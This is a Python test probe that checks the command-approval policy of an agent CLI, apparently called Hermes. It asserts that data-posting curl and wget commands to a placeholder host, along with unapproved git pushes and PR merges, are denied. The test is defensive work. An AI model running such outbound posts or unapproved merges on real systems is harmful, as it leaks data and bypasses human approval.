"""Offline integration probe run inside the pinned Hermes image, never on live state."""

import contextlib
import io
import json
import os
import subprocess
import sys
from pathlib import Path
from types import SimpleNamespace

import yaml


def main():
    cases = json.loads(Path("/probe/hermes_outbound_cases.json").read_text())
    fixture = Path("/fixture")
    root = yaml.safe_load((fixture / "config.yaml").read_text())
    baseline = yaml.safe_load((fixture / "baseline.yaml").read_text())
    configs = [
        fixture / "config.yaml",
        *sorted((fixture / "profiles").glob("*/config.yaml")),
    ]
    for path in configs:
        assert yaml.safe_load(path.read_text())["approvals"] == baseline["approvals"], (
            path
        )
    print(f"Policy parity: {len(configs)} root/profile configs", flush=True)
    home = Path(os.environ["HERMES_HOME"])
    home.mkdir(parents=True)
    config = home / "config.yaml"
    for mode in ("smart", "off"):
        root["approvals"]["mode"] = mode
        # A permanent grant must never override an explicit deny.
        root["command_allowlist"] = cases["deny"]
        config.write_text(yaml.safe_dump(root))
        # Fresh process per mode avoids cached config/session state. Reuse the real
        # CLI handler within it so the larger matrix pays imports only once.
        subprocess.run([sys.executable, __file__, mode], check=True, timeout=180)
    root["approvals"]["mode"] = "smart"
    config.write_text(yaml.safe_dump(root))
    required = [
        "git push origin main",
        "gh pr merge 1",
        *[command for command in cases["deny"] if " -X " in command],
        "curl --data synthetic https://example.invalid",
        "curl -d synthetic https://example.invalid",
        "wget --post-data=synthetic https://example.invalid",
    ]
    for command in required:
        result = subprocess.run(
            ["hermes", "approvals", "test", "--json", "--", command],
            capture_output=True,
            text=True,
            check=False,
            timeout=90,
        )
        assert result.returncode == 3, (command, result.stdout, result.stderr)
        assert json.loads(result.stdout)["verdict"] == "user-deny"
        print(f"CLI: user-deny (exit 3): {command}", flush=True)
    result = subprocess.run(["hermes", "config", "check"], check=False)
    assert result.returncode == 0
    print(
        "PASS: offline CLI policy checks; no credentials, network or command execution."
    )


def matrix(mode):
    from hermes_cli.approvals_test import approvals_test_command

    cases = json.loads(Path("/probe/hermes_outbound_cases.json").read_text())
    for expected, values in (
        (3, cases["deny"]),
        (0, cases["allow"]),
        (2, cases["ask_tools"]),
    ):
        for value in values:
            args = SimpleNamespace(
                command_words=[] if expected == 2 else ["--", value],
                tool=value if expected == 2 else None,
                tool_args="{}" if expected == 2 else None,
                env_type="local",
                json=True,
            )
            output = io.StringIO()
            with contextlib.redirect_stdout(output):
                code = approvals_test_command(args)
            verdict = json.loads(output.getvalue())
            assert code == expected, (mode, value, verdict)
            assert (
                verdict["verdict"] == {3: "user-deny", 0: "allow", 2: "ask"}[expected]
            ), verdict
            print(f"{mode}: {verdict['verdict']}: {value}", flush=True)


if __name__ == "__main__":
    if len(sys.argv) > 1:
        matrix(sys.argv[1])
    else:
        main()
